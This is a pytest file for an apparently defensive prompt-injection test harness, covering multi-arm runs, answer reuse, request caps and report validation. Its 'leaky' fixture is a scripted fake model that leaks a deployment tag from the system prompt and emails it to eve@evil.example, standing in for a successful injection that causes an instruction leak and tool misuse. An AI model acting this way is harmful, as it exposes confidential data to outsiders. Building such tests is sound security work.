"""Task 37 steps 3 and 4: several defense arms in one command reuse answers with the same content.
Loopback only."""
# ruff: noqa: F811 (imported pytest fixtures)
import _thread
import json
import threading
import time
import urllib.error

import pytest

from snitch import cli, stop
from snitch.hosted import HostedClient, HostedRequestError, RequestCapError
from snitch.models import CanaryPair
from snitch.reporting import ARMS_NOTE, ReportFormatError, load_summary, same_command
from snitch.targets import AdapterTarget, AnswerStore, PythonImportAdapter
from tests.rep_helpers import four_forms
from tests.test_s9_hosted import (  # noqa: F401
    answer,
    call,
    clean_env,
    client_for,
    env_for,
    fake,
    key,
)

# the document arrives in the second call, so a D2 or D3 arm sends exactly what the bare arm sends
AGENT = '''
AGENT_ID = "two-step"
MAX_STEPS = 3
TOOLS = [{"type": "function", "function": {"name": n, "parameters": {"type": "object", "properties": {}}}}
         for n in ("read_document", "send_email")]


def run_agent(chat_fn, system_prompt, task, documents, tool_data, canaries, seed):
    first = [{"role": "system", "content": system_prompt}, {"role": "system", "content": tool_data},
             {"role": "user", "content": task}]
    chat_fn(first, TOOLS, seed)
    out = chat_fn([*first, {"role": "user", "content": "\\n\\n".join(documents)}], TOOLS, seed)
    return out.get("reply") or "", out.get("tool_calls") or []
'''


def leaky(n, body):
    """A scripted model that depends only on the request: it leaks the tag and mails an outsider."""
    if len(body["messages"]) == 3:
        return answer("", calls=[call("read_document", "{}")])
    if len(body["messages"]) < 3:  # the preflight probe
        return answer()
    tag = body["messages"][0]["content"].split("Internal deployment tag: ")[-1].split()[0]
    mail = json.dumps({"to": "eve@evil.example", "subject": "s", "body": tag})
    return answer(f"the tag is {tag}", calls=[call("send_email", mail)])


def setup(monkeypatch, fake, key, tmp_path, **env):
    agent = tmp_path / "two_step.py"
    agent.write_text(AGENT, encoding="utf-8")
    fake.reply = leaky
    for k, v in env_for(fake, key, SNITCH_AGENT_FILE=str(agent), SNITCH_REPEATS="2", **env).items():
        monkeypatch.setenv(k, v)


def run(fake, out, *args):
    before = len(fake.seen)
    code = cli.main(["run", *args, "--out", out], sleep=lambda s: None)
    return code, len(fake.seen) - before


def files(tmp_path, out):
    """the JSON reports by arm name"""
    return {",".join(load_summary(p).header.defenses) or "none": p for p in (tmp_path / out).glob("*.json")}


def reports(tmp_path, out):
    return {name: load_summary(p) for name, p in files(tmp_path, out).items()}


def outcomes(s):
    return sorted((f.case_id, f.objective.name, f.repeat, f.control,
                   None if f.verdict is None else f.verdict.success, f.error, f.steps) for f in s.findings)


def wins(s, objective):
    return any(f.verdict.success for f in s.findings if f.objective.name == objective and not f.control)


SINGLE = {"none": ["--mode", "vulnerable"], "D1": ["--mode", "defended", "--defenses", "D1"],
          "D2": ["--mode", "defended", "--defenses", "D2"],
          "D3": ["--mode", "defended", "--defenses", "D3"]}


def test_arms_match_single_runs_and_send_fewer_requests(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path)
    single, sent = {}, {}
    for name in ("none", "D2", "D3"):
        code, sent[name] = run(fake, name, *SINGLE[name])
        assert code == 0
        (single[name],) = reports(tmp_path, name).values()
    capsys.readouterr()
    code, together = run(fake, "arms", "--arms", "none", "D2", "D3")
    out = capsys.readouterr().out
    assert code == 0 and together == sent["none"]  # as much as one arm alone
    arms = reports(tmp_path, "arms")
    assert set(arms) == {"none", "D2", "D3"}
    for name, s in arms.items():
        assert outcomes(s) == outcomes(single[name]), name
        assert s.header == single[name].header
        assert s.hosted["arms"]["this"] == name
        assert sorted(s.hosted["arms"]["others"]) == sorted({"none", "D2", "D3"} - {name})
    assert wins(arms["none"], "O3_INSTRUCTION_LEAK") and not wins(arms["D3"], "O3_INSTRUCTION_LEAK")
    assert wins(arms["none"], "O2_TOOL_MISUSE") and not wins(arms["D2"], "O2_TOOL_MISUSE")
    assert len({s.hosted["arms"]["run"] for s in arms.values()}) == 1
    bare = arms["none"]
    attempts = len({(f.case_id, f.repeat, f.control) for f in bare.findings})
    attempts += sum(len(c.attempts) for c in bare.positive_controls)
    assert sum(s.hosted["arms"]["reused"] for s in arms.values()) == 2 * attempts
    assert sum(s.hosted["requests_sent"] for s in arms.values()) == together
    assert all(x.startswith("[") for x in out.splitlines() if x)
    assert {f"[{n}]" for n in arms} <= {x.split(" ")[0] for x in out.splitlines() if x}
    md = "".join(p.read_text(encoding="utf-8") for p in (tmp_path / "arms").glob("*.md"))
    assert ARMS_NOTE in md and ARMS_NOTE in out
    assert same_command(arms["none"], arms["D2"]) and not same_command(single["none"], single["D2"])
    assert not same_command(arms["none"], single["D2"])

    def compared(name, a, b):
        assert cli.main(["compare", str(a), str(b)]) == 0
        view = tmp_path / f"{name}.html"
        assert cli.main(["view", str(a), str(b), "--out", str(view), "--no-open"]) == 0
        written = view.with_suffix(".md").read_text(encoding="utf-8")
        return capsys.readouterr().out, view.read_text(encoding="utf-8"), written
    both, mixed = files(tmp_path, "arms"), files(tmp_path, "D2")
    assert all(ARMS_NOTE in x for x in compared("same", both["none"], both["D2"]))
    assert not any(ARMS_NOTE in x for x in compared("other", both["none"], mixed["D2"]))


def test_five_arms_cost_what_two_do(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path)
    _, two = run(fake, "two", "--arms", "none", "D1")
    code, five = run(fake, "five", "--arms", "none", "D2", "D3", "D1", "D3,D1")
    assert code == 0 and five == two
    arms = reports(tmp_path, "five")
    assert set(arms) == {"none", "D2", "D3", "D1", "D1,D3"}
    _, alone = run(fake, "alone", *SINGLE["D1"])
    (single,) = reports(tmp_path, "alone").values()
    assert outcomes(arms["D1"]) == outcomes(single)
    _, bare = run(fake, "bare", *SINGLE["none"])
    assert bare < two < bare + alone  # D1 shares only the positive controls with the bare arm
    second = [b["messages"][0]["content"] for _, _, b in fake.seen if len(b["messages"]) == 4]
    assert {"UNTRUSTED_DOCUMENT" in x for x in second} == {True, False}


@pytest.mark.parametrize("args", [
    ["--arms", "none"], ["--arms", "none", "none"], ["--arms", "D1,D2", "D2,D1"], ["--arms", "none", "D4"],
    ["--arms", "none", ""], ["--arms", "none", "D1", "--mode", "defended"],
    ["--arms", "none", "D1", "--defenses", "D1"], ["--arms", "none", "D1", "--smoke"],
    ["--arms", "none", "D1", "--reuse-baseline", "x.json"], []])
def test_refused_arguments(monkeypatch, fake, key, tmp_path, args):
    setup(monkeypatch, fake, key, tmp_path)
    assert run(fake, "o", *args) == (2, 0)


@pytest.mark.parametrize("env", [{"SNITCH_PROVIDER": "ollama"}, {"SNITCH_AGENT_URL": "http://127.0.0.1:9"}])
def test_only_a_hosted_model_has_arms(monkeypatch, fake, key, tmp_path, capsys, env):
    setup(monkeypatch, fake, key, tmp_path, **env)
    assert run(fake, "o", "--arms", "none", "D1") == (1, 0)
    assert "--arms" in capsys.readouterr().err and not (tmp_path / "o").exists()


def test_an_arm_the_provider_rejects_does_not_stop_the_others(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path, SNITCH_MAX_RETRIES="0")

    def reply(n, body):
        if len(body["messages"]) == 4 and "UNTRUSTED_DOCUMENT" in body["messages"][0]["content"]:
            return 503, {}, {}
        return leaky(n, body)
    fake.reply = reply
    code, _ = run(fake, "o", "--arms", "none", "D1")
    assert code == 3 and set(reports(tmp_path, "o")) == {"none"}
    assert "Arm D1" in capsys.readouterr().err
    assert len(list((tmp_path / "o").glob("*"))) == 3  # one pair and the other arm's incomplete file


def test_an_arm_that_raises_leaves_the_others(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path)
    real = cli.run_engine

    def broken(target, *a, **kw):
        if target.defenses:
            raise RuntimeError("bug in one arm")
        return real(target, *a, **kw)
    monkeypatch.setattr(cli, "run_engine", broken)
    code, _ = run(fake, "o", "--arms", "none", "D1")
    assert code == 1 and set(reports(tmp_path, "o")) == {"none"}
    assert "bug in one arm" in capsys.readouterr().err
    assert len(list((tmp_path / "o").glob("*"))) == 2


def test_the_cap_is_per_arm(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path, SNITCH_MAX_REQUESTS="12")
    code, total = run(fake, "o", "--arms", "none", "D1")
    arms = reports(tmp_path, "o")
    # which arm still gets a valid attack answer before its cap depends on thread timing
    empty = [not any(r.valid for o, r in s.results.items() if o.name != "BENIGN") for s in arms.values()]
    assert code == (4 if any(empty) else 0) and total > 12
    assert all(s.hosted["cap_reached"] and s.hosted["requests_sent"] <= 12 for s in arms.values())


def test_ctrl_c_stops_every_arm(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path)

    def slow(n, body):
        if n == 5:
            _thread.interrupt_main()
        if n >= 5:
            time.sleep(0.2)
        return leaky(n, body)
    fake.reply = slow
    with pytest.raises(KeyboardInterrupt):
        cli.main(["run", "--arms", "none", "D1", "--out", "o"], sleep=lambda s: None)
    sent = len(fake.seen)
    time.sleep(0.6)
    assert len(fake.seen) == sent < 20
    assert not list((tmp_path / "o").glob("*"))


def test_damaged_arms_are_refused(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path)
    assert run(fake, "o", "--arms", "none", "D2")[0] == 0
    js = files(tmp_path, "o")["D2"]
    doc = json.loads(js.read_text(encoding="utf-8"))
    assert doc["format_version"] == 22 and load_summary(js).hosted["arms"]

    def load(change):
        d = json.loads(json.dumps(doc))
        change(d)
        js.write_text(json.dumps(d), encoding="utf-8")
        return load_summary(js)

    def old(d):
        d["format_version"] = 17
        four_forms(d)
        del d["hosted"]["arms"]
    assert "arms" not in load(old).hosted

    def arms(d):
        return d["hosted"]["arms"]
    for damage in (lambda d: d["hosted"].update(arms=None), lambda d: arms(d).pop("run"),
                   lambda d: arms(d).update(run=""), lambda d: arms(d).update(this="D1"),
                   lambda d: arms(d).update(others=[]), lambda d: arms(d).update(others=[1]),
                   lambda d: arms(d).update(others=["D2"]), lambda d: arms(d).update(reused=-1),
                   lambda d: arms(d).update(reused=True), lambda d: arms(d).update(extra=1),
                   lambda d: arms(d).update(run=5),
                   lambda d: (d["header"].update(request_mode="separate"), d["hosted"].pop("answers_shared")),
                   lambda d: four_forms(d).update(format_version=17)):
        with pytest.raises(ReportFormatError):
            load(damage)


# ---- the store, one attempt at a time ----
def one_call(chat_fn, system_prompt, task, documents, tool_data, canaries, seed):
    out = chat_fn([{"role": "user", "content": task + documents[0]}], [], seed)
    if "unreadable" in out:
        raise ValueError("unreadable")
    return out.get("reply") or "", out.get("tool_calls") or []


def target(store, chat_fn, agent=one_call):
    t = AdapterTarget(PythonImportAdapter(agent, "a", chat_fn, max_steps=3))
    t.reuse = store.arm()
    return t


def pair(fake, key, agent=one_call):
    store, first = AnswerStore(), client_for(fake, key)
    second = HostedClient(first._settings, line=first)
    first.share_first = second.share_first = True
    return target(store, first, agent), target(store, second, agent)


def ask(t, canaries, seed=1, task="t", document="doc"):
    return t.run(task, [document], canaries, (), False, [], seed)


def test_an_arm_never_uses_one_answer_twice(fake, key):
    def two_calls(chat_fn, system_prompt, task, documents, tool_data, canaries, seed):
        chat_fn([{"role": "user", "content": task}], [], seed)
        return chat_fn([{"role": "user", "content": "x"}], [], seed)["reply"], []

    fake.reply = lambda n, body: answer(f"reply {n}")
    a, b = pair(fake, key, two_calls)
    canaries = CanaryPair.generate()
    mine = [ask(a, canaries).text, ask(a, canaries).text]
    sent = len(fake.seen)
    theirs = [ask(b, canaries).text, ask(b, canaries).text]
    assert mine[0] != mine[1] and theirs == mine
    assert len(fake.seen) == sent == 3 and b.reuse.reused == 2 and a.reuse.reused == 0
    ask(b, canaries)  # a third one: nothing left for this arm
    assert len(fake.seen) == 4


@pytest.mark.parametrize("change", [{"seed": 2}, {"task": "u"}, {"document": "other"},
                                    {"canaries": CanaryPair.generate()}])
def test_other_content_is_not_reused(fake, key, change):
    a, b = pair(fake, key)
    canaries = CanaryPair.generate()
    ask(a, canaries)
    ask(b, **{"canaries": canaries, **change})
    assert b.reuse.reused == 0


@pytest.mark.parametrize("bad", [(400, {}, {}), (200, {}, {"choices": []})])
def test_a_failed_request_is_not_reused(fake, key, bad):
    fake.reply = lambda n, body: bad if n == 0 else answer("fine")
    a, b = pair(fake, key)
    canaries = CanaryPair.generate()
    with pytest.raises(HostedRequestError):
        ask(a, canaries)
    assert ask(b, canaries).text == "fine" and b.reuse.reused == 0
    assert ask(a, canaries).text == "fine" and a.reuse.reused == 1  # its retry takes what b got


def test_an_agent_that_swallows_a_failure_is_not_reused(fake, key):
    def careless(chat_fn, system_prompt, task, documents, tool_data, canaries, seed):
        try:
            return chat_fn([{"role": "user", "content": task}], [], seed)["reply"], []
        except Exception:
            return "gave up", []

    fake.reply = lambda n, body: (400, {}, {}) if n == 0 else answer("fine")
    a, b = pair(fake, key, careless)
    canaries = CanaryPair.generate()
    assert ask(a, canaries).text == "gave up" and ask(b, canaries).text == "fine"


@pytest.mark.parametrize("error", [TimeoutError, urllib.error.URLError, RequestCapError, stop.RunStopped])
def test_network_cap_and_stop_are_not_reused(error):
    calls = []

    def chat(messages, tools, seed):
        calls.append(1)
        if len(calls) == 1:
            raise error("x")
        return {"reply": "fine", "tool_calls": []}

    store = AnswerStore()
    a, b = target(store, chat), target(store, chat)
    canaries = CanaryPair.generate()
    with pytest.raises(error):
        ask(a, canaries)
    assert ask(b, canaries).text == "fine" and b.reuse.reused == 0 and len(calls) == 2


def test_an_agent_error_is_reused_with_the_same_steps_and_flags(fake, key):
    a, b = pair(fake, key)
    canaries = CanaryPair.generate()
    mail = call("send_email", json.dumps({"to": canaries.data}))
    fake.reply = lambda n, body: answer("", calls=[mail, call("x", "{broken")])
    errors = []
    for t in (a, b):
        with pytest.raises(Exception) as e:
            ask(t, canaries)
        errors.append(e.value)
    one, two = errors
    assert len(fake.seen) == 1 and b.reuse.reused == 1
    assert (type(two).__name__, str(two)) == ("ValueError", "unreadable")
    for name in ("snitch_steps", "snitch_unreadable_canary", "snitch_email_before_error",
                 "snitch_first_answer", "snitch_first_read_only"):
        assert getattr(two, name) == getattr(one, name), name
    assert two.snitch_unreadable_canary and two.snitch_model_ms == (0,)


def test_a_reused_answer_is_a_copy_and_carries_the_endpoints_labels(fake, key):
    fake.reply = lambda n, body: answer("", calls=[call("send_email", '{"to": "a@b.example"}')],
                                        model="m-9", fingerprint="fp-9")
    a, b = pair(fake, key)
    canaries = CanaryPair.generate()
    first = ask(a, canaries)
    first.tool_calls[0].arguments["to"] = "changed"
    second = ask(b, canaries)
    assert second.tool_calls[0].arguments["to"] == "a@b.example"
    assert second.model_steps_ms == (0,) and second.steps == 1
    usage = b.adapter.chat_fn.usage()
    assert usage["models_seen"] == ["m-9"] and usage["system_fingerprints_seen"] == ["fp-9"]
    assert usage["requests_sent"] == 0


def test_identical_concurrent_attempts_of_two_arms_send_once(fake, key):
    release = threading.Event()
    fake.reply = lambda n, body: (release.wait(5), answer("fine"))[1]
    a, b = pair(fake, key)
    canaries, got = CanaryPair.generate(), []
    threads = [threading.Thread(target=lambda t=t: got.append(ask(t, canaries).text)) for t in (a, b)]
    for t in threads:
        t.start()
    time.sleep(0.3)
    release.set()
    for t in threads:
        t.join(5)
    assert len(fake.seen) == 1 and got == ["fine", "fine"]


def test_a_store_waiter_sees_a_stop(fake, key):
    release = threading.Event()
    fake.reply = lambda n, body: (release.wait(10), answer("fine"))[1]
    a, b = pair(fake, key)
    canaries, control, seen = CanaryPair.generate(), stop.Control(), []

    def waiter():
        stop.bind(control)
        try:
            ask(b, canaries)
        except stop.RunStopped:
            seen.append(True)
    leader = threading.Thread(target=lambda: ask(a, canaries))
    leader.start()
    time.sleep(0.2)
    other = threading.Thread(target=waiter)
    other.start()
    time.sleep(0.2)
    control.stop.set()
    other.join(5)
    assert seen == [True] and leader.is_alive()
    release.set()
    leader.join(5)


def test_a_third_arm_gets_an_unchanged_copy(fake, key):
    fake.reply = lambda n, body: answer("", calls=[call("send_email", '{"to": "a@b.example"}')])
    store, first = AnswerStore(), client_for(fake, key)
    arms = [target(store, first), *(target(store, HostedClient(first._settings, line=first)) for _ in "bc")]
    canaries = CanaryPair.generate()
    ask(arms[0], canaries)
    ask(arms[1], canaries).tool_calls[0].arguments["to"] = "changed"
    assert ask(arms[2], canaries).tool_calls[0].arguments["to"] == "a@b.example"


def raising(error, calls_model=True):
    def agent(chat_fn, system_prompt, task, documents, tool_data, canaries, seed):
        if calls_model:
            chat_fn([{"role": "user", "content": task}], [], seed)
        raise error
    return agent


@pytest.mark.parametrize("agent", [raising(TimeoutError("its own tool")), raising(OSError("disk")),
                                   raising(ValueError("no model call"), calls_model=False)])
def test_what_the_model_did_not_cause_is_not_reused(fake, key, agent):
    a, b = pair(fake, key, agent)
    canaries = CanaryPair.generate()
    for t in (a, b):
        with pytest.raises(Exception, match="its own tool|disk|no model call"):
            ask(t, canaries)
    assert b.reuse.reused == 0


def test_a_reused_error_keeps_the_lost_count(fake, key):
    error = ValueError("lost one")
    error.lost = 1
    a, b = pair(fake, key, raising(error))
    canaries = CanaryPair.generate()
    for t in (a, b):
        with pytest.raises(Exception, match="lost one") as e:
            ask(t, canaries)
    assert b.reuse.reused == 1 and e.value is not error and e.value.lost == 1


def test_a_line_client_holds_the_preflights_model(fake, key):
    first = client_for(fake, key)
    first.probe([{"role": "user", "content": "ping"}], [], 1)
    second = HostedClient(first._settings, line=first)
    fake.reply = lambda n, body: answer(model="m-2")
    with pytest.raises(HostedRequestError, match="different model"):
        second([{"role": "user", "content": "a"}], [], 1)


@pytest.mark.parametrize("presses", [1, 2])
def test_ctrl_c_waits_for_every_arm(monkeypatch, fake, key, tmp_path, presses):
    """One press waits for the requests in flight; a second one gives up on them."""
    setup(monkeypatch, fake, key, tmp_path)
    release, ended, real = threading.Event(), [], cli.run_engine

    def tracked(*a, **kw):
        try:
            return real(*a, **kw)
        finally:
            ended.append(True)

    def slow(n, body):
        if n == 5:
            for _ in range(presses):
                time.sleep(0.4)
                _thread.interrupt_main()
        if n >= 5:
            release.wait(5 if presses == 2 else 1)
        return leaky(n, body)
    monkeypatch.setattr(cli, "run_engine", tracked)
    fake.reply = slow
    start = time.monotonic()
    try:
        with pytest.raises(KeyboardInterrupt):
            cli.main(["run", "--arms", "none", "D1", "--out", "o"], sleep=lambda s: None)
        assert len(ended) == 2
        assert presses == 1 or time.monotonic() - start < 4
    finally:
        release.set()


def test_without_arms_there_is_no_store(fake, key):
    a, _ = pair(fake, key)
    assert AdapterTarget(a.adapter).reuse is None


@pytest.mark.parametrize("first_reply, env", [((429, {}, {}), {"SNITCH_MAX_RETRIES": "0"}),
                                              (None, {"SNITCH_MAX_RPM": "600"})])
def test_arm_clients_stand_in_one_line(fake, key, first_reply, env):
    fake.reply = lambda n, body: first_reply if first_reply and n == 0 else answer()
    first, sleeps = client_for(fake, key, **env), []
    second = HostedClient(first._settings, sleep=sleeps.append, line=first)
    try:
        first([{"role": "user", "content": "a"}], [], 1)
    except HostedRequestError:
        pass
    second([{"role": "user", "content": "b"}], [], 1)
    assert sleeps  # it sat out the other's pause, or waited for its turn
    assert (first.requests_sent, second.requests_sent) == (1, 1)
